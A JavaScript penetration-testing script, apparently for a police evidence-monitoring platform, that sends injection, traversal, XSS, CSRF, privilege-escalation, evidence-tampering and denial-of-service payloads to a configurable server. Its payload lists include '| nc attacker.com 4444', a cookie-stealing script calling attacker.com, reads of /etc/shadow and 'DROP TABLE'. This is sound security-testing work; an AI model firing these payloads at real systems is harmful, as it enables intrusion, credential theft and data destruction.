/**
 * Penetration Testing Script for Police Station Remote Monitoring Platform v3.0
 * 
 * Automated penetration testing including:
 * - OWASP Top 10 vulnerability testing
 * - Authentication bypass attempts
 * - Authorization testing
 * - Session hijacking attempts
 * - Evidence tampering detection
 * - Network security testing
 * - API fuzzing
 */

const axios = require('axios');
const crypto = require('crypto');
const { exec } = require('child_process');
const util = require('util');
const execPromise = util.promisify(exec);

class PenetrationTester {
    constructor(config = {}) {
        this.baseUrl = config.baseUrl || 'http://localhost:5000';
        this.results = {
            tests: [],
            successful_exploits: [],
            blocked_attacks: [],
            vulnerabilities: []
        };
    }

    async runFullPenTest() {
        console.log('\n╔══════════════════════════════════════════════════════════════╗');
        console.log('║   Penetration Testing Suite - Platform v3.0                  ║');
        console.log('║   WARNING: For authorized security testing only              ║');
        console.log('╚══════════════════════════════════════════════════════════════╝\n');

        await this.testAuthenticationBypass();
        await this.testSQLInjection();
        await this.testNoSQLInjection();
        await this.testCommandInjection();
        await this.testDirectoryTraversal();
        await this.testXSSAttacks();
        await this.testCSRFAttacks();
        await this.testSessionHijacking();
        await this.testPrivilegeEscalation();
        await this.testEvidenceTampering();
        await this.testAPIFuzzing();
        await this.testDenialOfService();
        await this.testNetworkSecurity();

        this.generatePentestReport();
    }

    async testAuthenticationBypass() {
        console.log('\n[1/13] Testing Authentication Bypass...');

        const attacks = [
            {
                name: 'SQL Injection Login Bypass',
                payload: {
                    username: "admin' OR '1'='1' --",
                    password: "anything"
                }
            },
            {
                name: 'NoSQL Injection Login Bypass',
                payload: {
                    username: { "$ne": null },
                    password: { "$ne": null }
                }
            },
            {
                name: 'Boolean-based Blind SQLi',
                payload: {
                    username: "admin' AND '1'='1",
                    password: "admin' AND '1'='1"
                }
            },
            {
                name: 'Always True Condition',
                payload: {
                    username: "admin' OR 1=1--",
                    password: "' OR '1'='1"
                }
            }
        ];

        for (const attack of attacks) {
            try {
                const response = await axios.post(`${this.baseUrl}/api/auth/login`, attack.payload, {
                    timeout: 5000
                });

                if (response.status === 200 && response.data.token) {
                    this.logVulnerability('CRITICAL', attack.name, 'Authentication bypass successful', attack.payload);
                } else {
                    this.logBlockedAttack(attack.name, 'Authentication bypass blocked');
                }
            } catch (error) {
                if (error.response?.status === 401 || error.response?.status === 400) {
                    this.logBlockedAttack(attack.name, 'Authentication bypass blocked');
                } else {
                    this.logTest(attack.name, 'ERROR', error.message);
                }
            }
        }

        console.log('✓ Authentication bypass tests completed');
    }

    async testSQLInjection() {
        console.log('\n[2/13] Testing SQL Injection...');

        const sqlPayloads = [
            "' OR '1'='1",
            "1' AND '1'='1",
            "'; DROP TABLE devices; --",
            "' UNION SELECT * FROM users--",
            "admin'--",
            "' OR 1=1--",
            "1' ORDER BY 10--+",
            "' UNION SELECT NULL, NULL, NULL--"
        ];

        for (const payload of sqlPayloads) {
            try {
                const response = await axios.get(`${this.baseUrl}/api/devices/search?query=${encodeURIComponent(payload)}`, {
                    timeout: 5000
                });

                // Check for SQL error messages
                const errorPatterns = ['syntax error', 'mysql', 'postgresql', 'sqlite', 'ORA-', 'SQLSTATE'];
                const responseText = JSON.stringify(response.data);

                if (errorPatterns.some(pattern => responseText.toLowerCase().includes(pattern))) {
                    this.logVulnerability('CRITICAL', 'SQL Injection', 'SQL error message exposed', { payload });
                } else if (response.status === 200) {
                    this.logBlockedAttack('SQL Injection', `Payload: ${payload}`);
                }
            } catch (error) {
                if (error.response?.status === 400) {
                    this.logBlockedAttack('SQL Injection', `Payload blocked: ${payload}`);
                }
            }
        }

        console.log('✓ SQL Injection tests completed');
    }

    async testNoSQLInjection() {
        console.log('\n[3/13] Testing NoSQL Injection...');

        const nosqlPayloads = [
            { "$ne": null },
            { "$gt": "" },
            { "$regex": ".*" },
            { "$where": "this.password == this.username" },
            { "$or": [{"password": "weak"}, {"password": {"$ne": ""}}] }
        ];

        for (const payload of nosqlPayloads) {
            try {
                const response = await axios.post(`${this.baseUrl}/api/devices/search`, {
                    filter: payload
                }, { timeout: 5000 });

                if (response.status === 200 && Array.isArray(response.data) && response.data.length > 0) {
                    this.logVulnerability('HIGH', 'NoSQL Injection', 'NoSQL injection successful', { payload });
                }
            } catch (error) {
                if (error.response?.status === 400) {
                    this.logBlockedAttack('NoSQL Injection', 'NoSQL payload blocked');
                }
            }
        }

        console.log('✓ NoSQL Injection tests completed');
    }

    async testCommandInjection() {
        console.log('\n[4/13] Testing Command Injection...');

        const cmdPayloads = [
            "; ls -la",
            "| cat /etc/passwd",
            "&& whoami",
            "`id`",
            "$(uname -a)",
            "; cat /etc/shadow",
            "| nc attacker.com 4444"
        ];

        for (const payload of cmdPayloads) {
            try {
                const response = await axios.post(`${this.baseUrl}/api/hardware/remote-desktop/command/DEV-001`, {
                    command: `legitimate_command${payload}`
                }, { timeout: 5000 });

                // Check if command was executed
                const output = response.data.output || '';
                if (output.includes('root:') || output.includes('uid=') || output.includes('Linux')) {
                    this.logVulnerability('CRITICAL', 'Command Injection', 'Command injection successful', { payload, output });
                }
            } catch (error) {
                if (error.response?.status === 400 || error.response?.status === 403) {
                    this.logBlockedAttack('Command Injection', `Command blocked: ${payload}`);
                }
            }
        }

        console.log('✓ Command Injection tests completed');
    }

    async testDirectoryTraversal() {
        console.log('\n[5/13] Testing Directory Traversal...');

        const traversalPayloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..%252f..%252f..%252fetc%252fpasswd"
        ];

        for (const payload of traversalPayloads) {
            try {
                const response = await axios.get(`${this.baseUrl}/api/evidence/file/${encodeURIComponent(payload)}`, {
                    timeout: 5000
                });

                const content = response.data.content || JSON.stringify(response.data);
                if (content.includes('root:x:') || content.includes('[boot loader]')) {
                    this.logVulnerability('CRITICAL', 'Directory Traversal', 'Sensitive file accessed', { payload });
                }
            } catch (error) {
                if (error.response?.status === 400 || error.response?.status === 404) {
                    this.logBlockedAttack('Directory Traversal', `Path blocked: ${payload}`);
                }
            }
        }

        console.log('✓ Directory Traversal tests completed');
    }

    async testXSSAttacks() {
        console.log('\n[6/13] Testing XSS Attacks...');

        const xssPayloads = [
            '<script>alert(document.cookie)</script>',
            '<img src=x onerror=alert("XSS")>',
            '<svg onload=alert(1)>',
            'javascript:alert("XSS")',
            '<iframe src="javascript:alert(\'XSS\')">',
            '<body onload=alert("XSS")>',
            '"><script>new Image().src="http://attacker.com/steal?cookie="+document.cookie</script>'
        ];

        for (const payload of xssPayloads) {
            try {
                // Test reflected XSS
                const response = await axios.get(`${this.baseUrl}/api/devices/search?query=${encodeURIComponent(payload)}`, {
                    timeout: 5000
                });

                const responseText = JSON.stringify(response.data);
                if (responseText.includes('<script>') || responseText.includes('onerror=') || responseText.includes('onload=')) {
                    this.logVulnerability('HIGH', 'Reflected XSS', 'XSS payload reflected in response', { payload });
                }

                // Test stored XSS
                const storeResponse = await axios.post(`${this.baseUrl}/api/evidence/collect`, {
                    deviceId: 'DEV-XSS-TEST',
                    caseId: 'FIR-XSS-TEST',
                    description: payload
                }, { timeout: 5000 });

                if (storeResponse.status === 201) {
                    const evidenceId = storeResponse.data.evidenceId;
                    const retrieveResponse = await axios.get(`${this.baseUrl}/api/evidence/${evidenceId}`, {
                        timeout: 5000
                    });

                    if (retrieveResponse.data.description === payload) {
                        this.logVulnerability('HIGH', 'Stored XSS', 'XSS payload stored unsanitized', { payload });
                    }
                }
            } catch (error) {
                if (error.response?.status === 400) {
                    this.logBlockedAttack('XSS', `XSS payload blocked: ${payload.substring(0, 50)}...`);
                }
            }
        }

        console.log('✓ XSS Attack tests completed');
    }

    async testCSRFAttacks() {
        console.log('\n[7/13] Testing CSRF Attacks...');

        try {
            const response = await axios.post(`${this.baseUrl}/api/evidence/delete/evidence_001`, {}, {
                headers: {
                    'Origin': 'https://malicious-attacker-site.com',
                    'Referer': 'https://malicious-attacker-site.com/csrf-attack.html'
                },
                timeout: 5000
            });

            if (response.status === 200) {
                this.logVulnerability('HIGH', 'CSRF', 'CSRF attack successful - state-changing operation executed', {});
            }
        } catch (error) {
            if (error.response?.status === 403 || error.response?.status === 401) {
                this.logBlockedAttack('CSRF', 'CSRF attack blocked by origin validation');
            }
        }

        console.log('✓ CSRF Attack tests completed');
    }

    async testSessionHijacking() {
        console.log('\n[8/13] Testing Session Hijacking...');

        // Test 1: Session fixation
        try {
            const fixedToken = 'FIXED_SESSION_TOKEN_12345';
            const response = await axios.post(`${this.baseUrl}/api/auth/login`, {
                username: 'test_user',
                password: 'password'
            }, {
                headers: {
                    'Cookie': `sessionId=${fixedToken}`
                },
                timeout: 5000
            });

            if (response.data.token === fixedToken || response.headers['set-cookie']?.includes(fixedToken)) {
                this.logVulnerability('HIGH', 'Session Fixation', 'Session fixation vulnerability detected', {});
            }
        } catch (error) {
            this.logBlockedAttack('Session Fixation', 'Session fixation prevented');
        }

        // Test 2: Session token prediction
        try {
            const tokens = [];
            for (let i = 0; i < 5; i++) {
                const response = await axios.post(`${this.baseUrl}/api/auth/login`, {
                    username: `test_user_${i}`,
                    password: 'password'
                }, { timeout: 5000 });

                if (response.data.token) {
                    tokens.push(response.data.token);
                }
            }

            if (tokens.length >= 3) {
                const entropy = this.calculateEntropy(tokens.join(''));
                if (entropy < 3.5) {
                    this.logVulnerability('MEDIUM', 'Weak Session Token', 'Session tokens have low entropy', { entropy });
                }
            }
        } catch (error) {
            // Expected if users don't exist
        }

        console.log('✓ Session Hijacking tests completed');
    }

    async testPrivilegeEscalation() {
        console.log('\n[9/13] Testing Privilege Escalation...');

        try {
            // Attempt to access admin endpoint with regular user token
            const userToken = 'mock_regular_user_token';
            const response = await axios.get(`${this.baseUrl}/api/admin/users`, {
                headers: {
                    'Authorization': `Bearer ${userToken}`
                },
                timeout: 5000
            });

            if (response.status === 200) {
                this.logVulnerability('CRITICAL', 'Privilege Escalation', 'Regular user accessed admin endpoint', {});
            }
        } catch (error) {
            if (error.response?.status === 403 || error.response?.status === 401) {
                this.logBlockedAttack('Privilege Escalation', 'Admin access properly restricted');
            }
        }

        // Test role manipulation
        try {
            const response = await axios.post(`${this.baseUrl}/api/auth/register`, {
                username: 'attacker',
                password: 'password123',
                role: 'ADMIN' // Attempting to set admin role
            }, { timeout: 5000 });

            if (response.status === 201 && response.data.role === 'ADMIN') {
                this.logVulnerability('CRITICAL', 'Role Manipulation', 'User can set their own role during registration', {});
            }
        } catch (error) {
            if (error.response?.status === 400 || error.response?.status === 403) {
                this.logBlockedAttack('Role Manipulation', 'Role setting properly restricted');
            }
        }

        console.log('✓ Privilege Escalation tests completed');
    }

    async testEvidenceTampering() {
        console.log('\n[10/13] Testing Evidence Tampering...');

        try {
            // Attempt to modify evidence hash
            const response = await axios.put(`${this.baseUrl}/api/evidence/evidence_001`, {
                hash: 'tampered_hash_value_123'
            }, { timeout: 5000 });

            if (response.status === 200) {
                this.logVulnerability('CRITICAL', 'Evidence Tampering', 'Evidence hash can be modified', {});
            }
        } catch (error) {
            if (error.response?.status === 403 || error.response?.status === 400) {
                this.logBlockedAttack('Evidence Tampering', 'Evidence hash modification blocked');
            }
        }

        // Test chain of custody manipulation
        try {
            const response = await axios.post(`${this.baseUrl}/api/evidence/evidence_001/custody`, {
                action: 'DELETED',
                timestamp: new Date('2020-01-01'), // Past timestamp
                officer: 'fake_officer'
            }, { timeout: 5000 });

            if (response.status === 200) {
                this.logVulnerability('CRITICAL', 'Chain of Custody Tampering', 'Chain of custody can be manipulated', {});
            }
        } catch (error) {
            if (error.response?.status === 403 || error.response?.status === 400) {
                this.logBlockedAttack('Chain of Custody Tampering', 'Chain manipulation blocked');
            }
        }

        console.log('✓ Evidence Tampering tests completed');
    }

    async testAPIFuzzing() {
        console.log('\n[11/13] Testing API Fuzzing...');

        const fuzzPayloads = [
            null,
            undefined,
            '',
            'A'.repeat(10000),
            -1,
            99999999999,
            { "$ne": null },
            ['array', 'instead', 'of', 'string'],
            { nested: { deeply: { object: 'value' } } },
            '<script>alert("fuzz")</script>'
        ];

        const endpoints = [
            { method: 'POST', path: '/api/devices/register', field: 'deviceId' },
            { method: 'POST', path: '/api/evidence/collect', field: 'caseId' },
            { method: 'GET', path: '/api/devices/FUZZ/status' }
        ];

        for (const endpoint of endpoints) {
            for (const payload of fuzzPayloads) {
                try {
                    let response;
                    if (endpoint.method === 'GET') {
                        const fuzzedPath = endpoint.path.replace('FUZZ', String(payload));
                        response = await axios.get(`${this.baseUrl}${fuzzedPath}`, { timeout: 5000 });
                    } else {
                        const body = { [endpoint.field]: payload };
                        response = await axios.post(`${this.baseUrl}${endpoint.path}`, body, { timeout: 5000 });
                    }

                    if (response.status === 500) {
                        this.logVulnerability('MEDIUM', 'API Fuzzing', 'Endpoint returned 500 error', {
                            endpoint: endpoint.path,
                            payload: typeof payload === 'object' ? JSON.stringify(payload).substring(0, 50) : String(payload).substring(0, 50)
                        });
                    }
                } catch (error) {
                    // Expected errors are OK
                    if (error.response?.status === 500) {
                        this.logVulnerability('MEDIUM', 'API Fuzzing', 'Endpoint crashed on fuzzing', {
                            endpoint: endpoint.path,
                            payload: typeof payload === 'object' ? JSON.stringify(payload).substring(0, 50) : String(payload).substring(0, 50)
                        });
                    }
                }
            }
        }

        console.log('✓ API Fuzzing tests completed');
    }

    async testDenialOfService() {
        console.log('\n[12/13] Testing Denial of Service...');

        // Test resource exhaustion
        try {
            const largePayload = 'A'.repeat(100 * 1024 * 1024); // 100MB
            const response = await axios.post(`${this.baseUrl}/api/evidence/collect`, {
                deviceId: 'DEV-001',
                caseId: 'FIR-001',
                content: largePayload
            }, { timeout: 10000 });

            if (response.status === 201) {
                this.logVulnerability('MEDIUM', 'Resource Exhaustion', 'Server accepts extremely large payloads', {
                    size: '100MB'
                });
            }
        } catch (error) {
            if (error.response?.status === 413) {
                this.logBlockedAttack('Resource Exhaustion', 'Large payload rejected');
            }
        }

        // Test algorithmic complexity
        try {
            const complexPayload = { a: { b: { c: { d: { e: { f: { g: { h: { i: { j: 'deep' } } } } } } } } } };
            const response = await axios.post(`${this.baseUrl}/api/devices/register`, complexPayload, {
                timeout: 5000
            });
        } catch (error) {
            if (error.code === 'ECONNABORTED') {
                this.logVulnerability('LOW', 'Algorithmic Complexity', 'Deeply nested JSON causes timeout', {});
            }
        }

        console.log('✓ Denial of Service tests completed');
    }

    async testNetworkSecurity() {
        console.log('\n[13/13] Testing Network Security...');

        // Test TLS/SSL
        try {
            const httpsUrl = this.baseUrl.replace('http://', 'https://');
            const response = await axios.get(`${httpsUrl}/api/health`, { timeout: 5000 });
            this.logBlockedAttack('TLS/SSL', 'HTTPS properly configured');
        } catch (error) {
            if (error.code === 'EPROTO' || error.code === 'UNABLE_TO_VERIFY_LEAF_SIGNATURE') {
                this.logVulnerability('HIGH', 'TLS/SSL', 'Invalid or self-signed certificate', {});
            } else if (this.baseUrl.startsWith('http://')) {
                this.logVulnerability('CRITICAL', 'TLS/SSL', 'HTTPS not enabled', {});
            }
        }

        // Test security headers
        try {
            const response = await axios.get(`${this.baseUrl}/api/health`, { timeout: 5000 });
            const headers = response.headers;

            if (!headers['x-content-type-options']) {
                this.logVulnerability('LOW', 'Security Headers', 'Missing X-Content-Type-Options header', {});
            }
            if (!headers['x-frame-options']) {
                this.logVulnerability('LOW', 'Security Headers', 'Missing X-Frame-Options header', {});
            }
        } catch (error) {
            // Ignore
        }

        console.log('✓ Network Security tests completed');
    }

    calculateEntropy(str) {
        const len = str.length;
        const frequencies = {};
        
        for (let i = 0; i < len; i++) {
            const char = str[i];
            frequencies[char] = (frequencies[char] || 0) + 1;
        }

        let entropy = 0;
        for (const char in frequencies) {
            const p = frequencies[char] / len;
            entropy -= p * Math.log2(p);
        }

        return entropy;
    }

    logVulnerability(severity, type, description, details) {
        const vuln = {
            severity,
            type,
            description,
            details,
            timestamp: new Date()
        };
        this.results.vulnerabilities.push(vuln);
        this.results.successful_exploits.push(vuln);
        console.log(`  ✗ VULNERABLE: ${type} - ${description}`);
    }

    logBlockedAttack(type, description) {
        this.results.blocked_attacks.push({
            type,
            description,
            timestamp: new Date()
        });
    }

    logTest(name, status, message) {
        this.results.tests.push({
            name,
            status,
            message,
            timestamp: new Date()
        });
    }

    generatePentestReport() {
        console.log('\n╔══════════════════════════════════════════════════════════════╗');
        console.log('║           Penetration Testing Report                         ║');
        console.log('╚══════════════════════════════════════════════════════════════╝\n');

        console.log('=== Summary ===');
        console.log(`Total Tests: ${this.results.tests.length}`);
        console.log(`Successful Exploits: ${this.results.successful_exploits.length}`);
        console.log(`Blocked Attacks: ${this.results.blocked_attacks.length}`);
        console.log(`Total Vulnerabilities: ${this.results.vulnerabilities.length}`);

        const criticalCount = this.results.vulnerabilities.filter(v => v.severity === 'CRITICAL').length;
        const highCount = this.results.vulnerabilities.filter(v => v.severity === 'HIGH').length;
        const mediumCount = this.results.vulnerabilities.filter(v => v.severity === 'MEDIUM').length;
        const lowCount = this.results.vulnerabilities.filter(v => v.severity === 'LOW').length;

        console.log(`\nBy Severity:`);
        console.log(`  Critical: ${criticalCount}`);
        console.log(`  High: ${highCount}`);
        console.log(`  Medium: ${mediumCount}`);
        console.log(`  Low: ${lowCount}`);

        if (this.results.successful_exploits.length > 0) {
            console.log('\n=== SUCCESSFUL EXPLOITS ===');
            this.results.successful_exploits.forEach((exploit, i) => {
                console.log(`\n${i + 1}. [${exploit.severity}] ${exploit.type}`);
                console.log(`   Description: ${exploit.description}`);
                if (Object.keys(exploit.details).length > 0) {
                    console.log(`   Details: ${JSON.stringify(exploit.details, null, 2)}`);
                }
            });
        }

        console.log('\n=== Security Posture Assessment ===');
        if (criticalCount > 0) {
            console.log('Status: ✗ CRITICAL - System is vulnerable to exploitation');
            console.log('Risk Level: EXTREME');
            console.log('Recommendation: DO NOT deploy to production. Immediate remediation required.');
        } else if (highCount > 0) {
            console.log('Status: ⚠ HIGH RISK - Significant vulnerabilities detected');
            console.log('Risk Level: HIGH');
            console.log('Recommendation: Address all high-severity issues before deployment.');
        } else if (mediumCount > 0) {
            console.log('Status: ⚠ MEDIUM RISK - Some vulnerabilities detected');
            console.log('Risk Level: MODERATE');
            console.log('Recommendation: Remediate medium-severity issues in next sprint.');
        } else {
            console.log('Status: ✓ GOOD - No critical vulnerabilities exploited');
            console.log('Risk Level: LOW');
            console.log('Recommendation: Proceed with deployment after final review.');
        }

        console.log('\n══════════════════════════════════════════════════════════════\n');

        // Save report
        const fs = require('fs');
        const path = require('path');
        const reportPath = path.join(__dirname, 'penetration-test-report.json');
        fs.writeFileSync(reportPath, JSON.stringify(this.results, null, 2));
        console.log(`Detailed report saved to: ${reportPath}\n`);

        return this.results;
    }
}

module.exports = PenetrationTester;

// Run if executed directly
if (require.main === module) {
    const tester = new PenetrationTester({
        baseUrl: process.env.TEST_BASE_URL || 'http://localhost:5000'
    });

    tester.runFullPenTest()
        .then(() => {
            console.log('Penetration testing completed');
            
            // Exit with error code if critical vulnerabilities found
            const criticalCount = tester.results.vulnerabilities.filter(v => v.severity === 'CRITICAL').length;
            if (criticalCount > 0) {
                process.exit(1);
            } else {
                process.exit(0);
            }
        })
        .catch((error) => {
            console.error('Penetration testing failed:', error);
            process.exit(1);
        });
}
